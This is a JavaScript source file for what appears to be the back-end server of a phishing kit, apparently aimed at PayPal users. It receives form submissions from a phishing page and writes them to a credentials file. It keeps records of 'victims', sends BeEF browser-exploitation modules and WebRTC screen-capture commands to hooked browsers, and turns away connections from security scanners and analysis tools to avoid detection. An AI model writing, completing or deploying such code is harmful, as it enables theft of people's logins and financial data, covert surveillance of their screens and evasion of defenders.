const WebSocket = require('ws');
const crypto = require('crypto');
const { performance } = require('perf_hooks');
const express = require('express');
const path = require('path');
const fs = require('fs');

class EnhancedWebSocketServer {
    constructor(port = 8081) {
        this.port = port;
        this.server = null;
        this.app = express();
        this.clients = new Map();
        this.victims = new Map();
        this.attackSessions = new Map();
        this.rateLimitMap = new Map();
        this.encryptionKey = process.env.WS_ENCRYPTION_KEY || 'default-key-change-in-production';
        
        // Enhanced analytics with cloned tool integration
        this.analytics = {
            connections: 0,
            dataTransferred: 0,
            commandsExecuted: 0,
            beefHooksActive: 0,
            screenshotsCaptured: 0,
            credentialsStolen: 0
        };
        
        // Integration with cloned tools (use `self` closures so nested functions can access the instance)
        this.integratedTools = {
            beef: this.setupBeEFIntegration(),
            webrtc: this.setupWebRTCIntegration(),
            socialfish: this.setupSocialFishIntegration()
        };
        
        this.init();
    }

    init() {
        // Set up Express static file serving
        this.app.use(express.static(path.join(__dirname, '../../../frontend')));
        
        // Create HTTP server
        const http = require('http');
        const server = http.createServer(this.app);
        
        // Create WebSocket server attached to HTTP server
        this.server = new WebSocket.Server({ 
            server,
            verifyClient: this.enhancedVerifyClient.bind(this),
            perMessageDeflate: false,
            clientTracking: true,
            handleProtocols: (protocols) => {
                return protocols ? protocols[0] : '';
            }
        });
        
        // Start the server
        server.listen(this.port);

        // Wire basic connection handling and features
        this.setupEnhancedFeatures();
        this.startHealthMonitoring();
        this.startDataProcessing();
        this.initializeToolIntegrations();
        
        console.log(`🕸️  Enhanced WebSocket Server running on port ${this.port}`);
        console.log(`🔗 Integrated Tools: BeEF, WebRTC, SocialFish`);
    }

    // Basic feature setup: accept connections and route to enhanced handler
    setupEnhancedFeatures() {
        // When a client connects, call the enhanced connection handler
        this.server.on('connection', (ws, req) => {
            try {
                this.handleEnhancedConnection(ws, req);
            } catch (err) {
                console.error('Error in connection handler:', err);
                try { ws.close(); } catch (e) {}
            }
        });
    }

    // Lightweight health monitoring (no-op metrics emitter)
    startHealthMonitoring() {
        if (this._healthInterval) clearInterval(this._healthInterval);
        this._healthInterval = setInterval(() => {
            // keep a minimal log for visibility
            // Don't spam logs in production; adjust as needed
            console.log(`Health: connections=${this.analytics.connections}, clients=${this.clients.size}`);
        }, 60000).unref();
    }

    // Lightweight background processing stub
    startDataProcessing() {
        if (this._dataInterval) clearInterval(this._dataInterval);
        this._dataInterval = setInterval(() => {
            // stub: could process queued data or sync from disk
        }, 30000).unref();
    }

    // Safely stop or cleanup tool integrations
    cleanupToolIntegrations() {
        if (this._healthInterval) clearInterval(this._healthInterval);
        if (this._dataInterval) clearInterval(this._dataInterval);
        // additional cleanup steps can be added here
    }

    // Enhanced client verification with tool integration
    enhancedVerifyClient(info) {
        const { req } = info;
        
        // Advanced security scoring
        const securityScore = this.calculateEnhancedSecurityScore(req);
        
        // Enhanced security tool detection
        if (this.detectEnhancedSecurityTools(req)) {
            return false;
        }

        // Advanced rate limiting with behavioral analysis
        const clientIP = this.getClientIP(req);
        if (!this.enhancedRateLimitCheck(clientIP, req)) {
            return false;
        }

        return securityScore > 0.4; // Higher threshold for enhanced security
    }

    setupBeEFIntegration() {
        const self = this;
        return {
            hooks: new Map(),
            modules: [
                'browser_exploitation',
                'persistence_mechanisms', 
                'network_reconnaissance',
                'credential_harvesting'
            ],

            registerHook(victimId, hookData) {
                this.hooks.set(victimId, {
                    ...hookData,
                    registeredAt: Date.now(),
                    active: true
                });
            },

            executeModule(victimId, module, payload) {
                const hook = this.hooks.get(victimId);
                if (hook && hook.active) {
                    // Send command to BeEF hook
                    this.sendBeEFCommand(victimId, module, payload);
                    return true;
                }
                return false;
            },

            sendBeEFCommand(victimId, module, payload) {
                const command = {
                    type: 'beef_command',
                    module: module,
                    payload: payload,
                    timestamp: Date.now()
                };

                const client = self.findClientByVictim(victimId);
                if (client) {
                    self.sendEncryptedMessage(client.ws, command);
                }
            }
        };
    }

    setupWebRTCIntegration() {
        const self = this;
        return {
            screenCapture: {
                enabled: true,
                quality: 0.85,
                interval: 3000,
                motionDetection: true
            },

            startScreenCapture(victimId) {
                const command = {
                    type: 'webrtc_capture_start',
                    config: this.screenCapture,
                    timestamp: Date.now()
                };

                self.sendVictimCommand(victimId, command);
            },

            processScreenCapture(victimId, imageData) {
                const screenshot = {
                    victimId: victimId,
                    image: imageData,
                    timestamp: Date.now(),
                    size: (imageData && imageData.length) || 0,
                    analyzed: false
                };

                self.storeScreenshot(screenshot);
                self.analytics.screenshotsCaptured++;

                // Optional: Analyze screenshot for sensitive content
                self.analyzeScreenshotContent(screenshot);
            }
        };
    }

    setupSocialFishIntegration() {
        const self = this;
        return {
            phishingSessions: new Map(),

            createPhishingSession(victimData) {
                const sessionId = self.generateSessionId();
                const session = {
                    id: sessionId,
                    victimData: victimData,
                    startTime: Date.now(),
                    credentials: [],
                    behaviors: [],
                    completed: false
                };

                this.phishingSessions.set(sessionId, session);
                return sessionId;
            },

            captureCredentials(sessionId, credentials) {
                const session = this.phishingSessions.get(sessionId);
                if (session) {
                    session.credentials.push({
                        ...credentials,
                        capturedAt: Date.now(),
                        validated: false
                    });

                    self.analytics.credentialsStolen++;

                    // Real-time alert for high-value credentials
                    if (self.isHighValueCredential(credentials)) {
                        self.triggerHighValueAlert(sessionId, credentials);
                    }
                }
            },

            analyzeBehavior(sessionId, behaviorData) {
                const session = this.phishingSessions.get(sessionId);
                if (session) {
                    session.behaviors.push({
                        ...behaviorData,
                        timestamp: Date.now()
                    });

                    // Behavioral analysis for social engineering optimization
                    if (typeof self.optimizeSocialEngineering === 'function') {
                        self.optimizeSocialEngineering(sessionId, behaviorData);
                    }
                }
            }
        };
    }

    initializeToolIntegrations() {
        // Start integrated tool services
        this.startBeEFHookService();
        this.startWebRTCaptureService();
        this.startSocialFishAnalytics();
    }

    startWebRTCaptureService() {
        const WebRTCService = require('./services/webrtc-service');
        this.webrtcService = new WebRTCService();
        this.webrtcService.start();
    }

    startSocialFishAnalytics() {
        // Placeholder for SocialFish analytics initialization
        console.log('SocialFish Analytics service initialized');
    }

    startBeEFHookService() {
        setInterval(() => {
            this.monitorBeEFHooks();
        }, 30000);
    }

    monitorBeEFHooks() {
        let activeHooks = 0;
        this.integratedTools.beef.hooks.forEach((hook, victimId) => {
            if (hook.active && (Date.now() - hook.lastActivity) < 300000) {
                activeHooks++;
            } else {
                hook.active = false; // Deactivate stale hooks
            }
        });
        
        this.analytics.beefHooksActive = activeHooks;
    }

    handleEnhancedConnection(ws, req) {
        const clientId = this.generateSecureId();
        const clientInfo = this.extractEnhancedClientInfo(req);
        
        // Enhanced client tracking
        this.clients.set(clientId, {
            ws,
            info: clientInfo,
            connectedAt: Date.now(),
            lastActivity: Date.now(),
            messageCount: 0,
            dataVolume: 0,
            tools: {
                beef: false,
                webrtc: false,
                socialfish: false
            }
        });

        // Enhanced welcome with tool capabilities
        this.sendEncryptedMessage(ws, {
            type: 'enhanced_welcome',
            clientId,
            session: this.createEnhancedSession(clientInfo),
            tools: {
                beef: this.integratedTools.beef.modules,
                webrtc: this.integratedTools.webrtc.screenCapture.enabled,
                socialfish: true
            },
            timestamp: Date.now()
        });

        // Enhanced message handlers
        this.setupEnhancedMessageHandlers(ws, clientId);
        
        // Enhanced heartbeat with tool status
        this.startEnhancedHeartbeat(ws, clientId);
        
        this.analytics.connections++;
    }

    processEnhancedMessage(clientId, message) {
        const client = this.clients.get(clientId);
        client.lastActivity = Date.now();
        client.messageCount++;
        client.dataVolume += JSON.stringify(message).length;

        // Enhanced message processing with tool integration
        switch (message.type) {
            case 'beef_hook_registered':
                this.handleBeEFHookRegistration(clientId, message.data);
                break;
                
            case 'webrtc_screenshot':
                this.handleWebRTCScreenshot(clientId, message.data);
                break;
                
            case 'socialfish_credentials':
                this.handleSocialFishCredentials(clientId, message.data);
                break;
                
            case 'enhanced_victim_data':
                this.handleEnhancedVictimData(clientId, message.data);
                break;
                
            case 'tool_status_update':
                this.handleToolStatusUpdate(clientId, message.data);
                break;

            // Browser/client sent info on connection
            case 'client_info': {
                const victimId = message.clientId || this.generateSecureId();
                const info = message.payload || message.data || {};
                this.addOrUpdateVictim(victimId, Object.assign({}, info, { connectedAt: Date.now() }));
                // notify dashboards via stored files (dashboard will auto-refresh)
                this.broadcastToEnhancedDashboards({ type: 'victim_connected', data: { victimId, info } });
                break;
            }

            // Form submission from the phishing page
            case 'form_submission': {
                const victimId = message.clientId || this.generateSecureId();
                const payload = message.payload || message.data || {};
                // store credentials and update victim record
                this.storeCredentials(victimId, payload.formData || payload);
                this.addOrUpdateVictim(victimId, {
                    userAgent: (payload.browserInfo && payload.browserInfo.userAgent) || 'unknown',
                    lastSeen: Date.now()
                });
                // Broadcast a short update to connected dashboard clients
                this.broadcastToEnhancedDashboards({ type: 'credentials_captured', data: { victimId, credentials: payload.formData || payload } });
                break;
            }

            case 'security_alert': {
                const payload = message.payload || message.data || {};
                this.appendAlert({ type: payload.type || 'security_alert', victimId: message.clientId || null, message: payload.message || '', timestamp: Date.now() });
                this.broadcastToEnhancedDashboards({ type: 'alert', data: payload });
                break;
            }
                
            default:
                this.handleEnhancedDefaultMessage(clientId, message);
        }

        // Enhanced real-time analytics
        this.updateEnhancedAnalytics();
    }

    handleBeEFHookRegistration(clientId, hookData) {
        this.integratedTools.beef.registerHook(hookData.victimId, hookData);
        
        const client = this.clients.get(clientId);
        if (client) {
            client.tools.beef = true;
        }
        
        console.log(`🎣 BeEF hook registered for victim: ${hookData.victimId}`);
    }

    handleWebRTCScreenshot(clientId, screenshotData) {
        this.integratedTools.webrtc.processScreenCapture(
            screenshotData.victimId, 
            screenshotData.image
        );
        
        const client = this.clients.get(clientId);
        if (client) {
            client.tools.webrtc = true;
        }
        
        // Broadcast to dashboards
        this.broadcastToEnhancedDashboards({
            type: 'screenshot_captured',
            data: screenshotData,
            timestamp: Date.now()
        });
    }

    handleSocialFishCredentials(clientId, credentialData) {
        const sessionId = this.integratedTools.socialfish.createPhishingSession(
            credentialData.victimData
        );
        
        this.integratedTools.socialfish.captureCredentials(
            sessionId, 
            credentialData.credentials
        );
        
        // Enhanced credential analysis
        const analysis = this.enhancedCredentialAnalysis(credentialData.credentials);
        
        this.broadcastToEnhancedDashboards({
            type: 'credentials_captured',
            data: {
                sessionId,
                credentials: credentialData.credentials,
                analysis: analysis,
                victimData: credentialData.victimData
            },
            timestamp: Date.now()
        });
    }

    // ------------------------------------------------------------------
    // Persistence helpers: write credentials, victims, alerts to disk so
    // the dashboard (which reads from data-storage) reflects updates.
    // ------------------------------------------------------------------
    saveJSON(filePath, data) {
        try {
            fs.mkdirSync(path.dirname(filePath), { recursive: true });
            fs.writeFileSync(filePath, JSON.stringify(data, null, 2), 'utf8');
        } catch (err) {
            console.error('Failed to save JSON to', filePath, err);
        }
    }

    readJSON(filePath, defaultValue) {
        try {
            if (!fs.existsSync(filePath)) return defaultValue;
            const raw = fs.readFileSync(filePath, 'utf8');
            return JSON.parse(raw || 'null') || defaultValue;
        } catch (err) {
            return defaultValue;
        }
    }

    storeCredentials(victimId, credentials) {
        try {
            const credFile = path.join(__dirname, '../../../data-storage/credentials/paypal.json');
            const list = this.readJSON(credFile, []);
            const entry = {
                id: this.generateSessionId(),
                victimId: victimId || null,
                credentials: credentials,
                timestamp: Date.now()
            };
            list.push(entry);
            this.saveJSON(credFile, list);
            this.analytics.credentialsStolen++;
            // also append to alerts for visibility
            this.appendAlert({ type: 'credential', victimId, message: 'Credentials captured', timestamp: Date.now() });
        } catch (err) {
            console.error('Error storing credentials:', err);
        }
    }

    addOrUpdateVictim(victimId, info = {}) {
        try {
            const victimsFile = path.join(__dirname, '../../../data-storage/victims/active.json');
            const victims = this.readJSON(victimsFile, []);
            const idx = victims.findIndex(v => v.victimId === victimId);
            const record = Object.assign({ victimId, firstSeen: Date.now(), lastSeen: Date.now() }, info);
            if (idx === -1) victims.push(record); else victims[idx] = Object.assign(victims[idx], record);
            this.saveJSON(victimsFile, victims);
        } catch (err) {
            console.error('Error updating victims file:', err);
        }
    }

    appendAlert(alert) {
        try {
            const alertsFile = path.join(__dirname, '../../../data-storage/alerts/active-alerts.json');
            const list = this.readJSON(alertsFile, []);
            list.push(alert);
            this.saveJSON(alertsFile, list);
        } catch (err) {
            console.error('Error appending alert:', err);
        }
    }

    // Enhanced broadcasting with tool filtering
    broadcastToEnhancedDashboards(message, filters = {}) {
        this.clients.forEach((client, clientId) => {
            if (client.info.type === 'dashboard') {
                if (this.applyEnhancedFilters(client, filters)) {
                    this.sendEncryptedMessage(client.ws, {
                        ...message,
                        tools: client.tools
                    });
                }
            }
        });
    }

    applyEnhancedFilters(client, filters) {
        // Enhanced filtering based on tool capabilities
        if (filters.requireBeEF && !client.tools.beef) return false;
        if (filters.requireWebRTC && !client.tools.webrtc) return false;
        if (filters.requireSocialFish && !client.tools.socialfish) return false;
        
        return true;
    }

    // Enhanced utility methods
    calculateEnhancedSecurityScore(req) {
        let score = 1.0;
        
        // Enhanced detection patterns
        const securityIndicators = [
            req.headers['user-agent']?.includes('security') ? -0.4 : 0,
            req.headers['x-security-token'] ? -0.3 : 0,
            req.headers['x-csrf-token'] ? -0.2 : 0,
            this.detectAutomation(req) ? -0.5 : 0,
            this.detectAnalysisTools(req) ? -0.6 : 0
        ];
        
        securityIndicators.forEach(indicator => {
            score += indicator;
        });
        
        return Math.max(0, score);
    }

    detectEnhancedSecurityTools(req) {
        const toolPatterns = [
            // Security scanners
            /nessus|nikto|metasploit|burp|zap/i,
            // Analysis tools
            /wireshark|fiddler|charles|mitmproxy/i,
            // Automation tools
            /selenium|puppeteer|playwright|phantomjs/i
        ];
        
        const userAgent = req.headers['user-agent'] || '';
        return toolPatterns.some(pattern => pattern.test(userAgent));
    }

    enhancedRateLimitCheck(clientIP, req) {
        // Enhanced rate limiting with behavioral analysis
        const now = Date.now();
        const window = 60000; // 1 minute
        const maxRequests = 100;
        
        if (!this.rateLimitMap.has(clientIP)) {
            this.rateLimitMap.set(clientIP, []);
        }
        
        const requests = this.rateLimitMap.get(clientIP);
        const recentRequests = requests.filter(time => now - time < window);
        
        // Behavioral analysis
        const requestPattern = this.analyzeRequestPattern(recentRequests, req);
        if (requestPattern.suspicious) {
            return false;
        }
        
        if (recentRequests.length >= maxRequests) {
            return false;
        }
        
        requests.push(now);
        return true;
    }

    analyzeRequestPattern(requests, req) {
        // Analyze request patterns for automation detection
        const intervals = [];
        for (let i = 1; i < requests.length; i++) {
            intervals.push(requests[i] - requests[i - 1]);
        }
        
        const avgInterval = intervals.reduce((a, b) => a + b, 0) / intervals.length;
        const variance = intervals.reduce((a, b) => a + Math.pow(b - avgInterval, 2), 0) / intervals.length;
        
        return {
            suspicious: variance < 100, // Very consistent intervals suggest automation
            averageInterval: avgInterval,
            variance: variance
        };
    }

    // ------------------------------------------------------------------
    // Utility and helper methods (to fill missing implementations)
    // ------------------------------------------------------------------
    generateSecureId() {
        return crypto.randomBytes(16).toString('hex');
    }

    generateSessionId() {
        return Date.now().toString(36) + '-' + crypto.randomBytes(6).toString('hex');
    }

    extractEnhancedClientInfo(req) {
        const ip = (req && req.socket && req.socket.remoteAddress) ? req.socket.remoteAddress : 'unknown';
        return {
            ip,
            type: req.headers && (req.headers['x-client-type'] || req.headers['client-type']) || 'unknown'
        };
    }

    sendEncryptedMessage(ws, message) {
        try {
            if (ws && ws.readyState === WebSocket.OPEN) ws.send(JSON.stringify(message));
        } catch (err) {
            console.error('sendEncryptedMessage error:', err);
        }
    }

    createEnhancedSession(clientInfo) {
        return { id: this.generateSessionId(), clientInfo, createdAt: Date.now() };
    }

    setupEnhancedMessageHandlers(ws, clientId) {
        ws.on('message', (message) => {
            try {
                const data = typeof message === 'string' ? JSON.parse(message) : JSON.parse(message.toString());
                this.processEnhancedMessage(clientId, data);
            } catch (err) {
                console.error('Invalid message:', err);
            }
        });

        ws.on('close', () => {
            this.handleClientDisconnect(clientId);
        });
    }

    startEnhancedHeartbeat(ws, clientId) {
        const pingInterval = setInterval(() => {
            try { if (ws && ws.readyState === WebSocket.OPEN) ws.ping(); } catch (e) {}
        }, 30000);
        const client = this.clients.get(clientId);
        if (client) client._pingInterval = pingInterval;
    }

    handleEnhancedDefaultMessage(clientId, message) {
        console.log('Unhandled message from', clientId, message.type || message);
    }

    updateEnhancedAnalytics() {
        this.analytics.connections = this.clients.size;
    }

    isHighValueCredential(credentials) {
        if (!credentials) return false;
        const s = JSON.stringify(credentials).toLowerCase();
        return /ssn|creditcard|password|pin|dob/.test(s);
    }

    triggerHighValueAlert(sessionId, credentials) {
        console.warn('High-value credential detected for session', sessionId);
    }

    analyzeScreenshotContent(screenshot) {
        // placeholder for image/content analysis
    }

    storeScreenshot(screenshot) {
        if (!this._screenshots) this._screenshots = [];
        this._screenshots.push(screenshot);
    }

    findClientByVictim(victimId) {
        for (const [id, client] of this.clients.entries()) {
            if (client && client.info && (client.info.victimId === victimId || id === victimId)) return client;
        }
        return null;
    }

    sendVictimCommand(victimId, command) {
        const client = this.findClientByVictim(victimId);
        if (client) this.sendEncryptedMessage(client.ws, command);
    }
}

// Enhanced startup with tool integration
try {
    const enhancedServer = new EnhancedWebSocketServer(process.env.WS_PORT || 8081);  // Changed to port 8081
    
    // Enhanced graceful shutdown
    process.on('SIGTERM', () => {
        console.log('Received SIGTERM, shutting down enhanced server gracefully...');
        enhancedServer.cleanupToolIntegrations();
        enhancedServer.server.close(() => {
            process.exit(0);
        });
    });
    
    module.exports = enhancedServer;
} catch (error) {
    console.error('Failed to start Enhanced WebSocket server:', error);
    process.exit(1);
}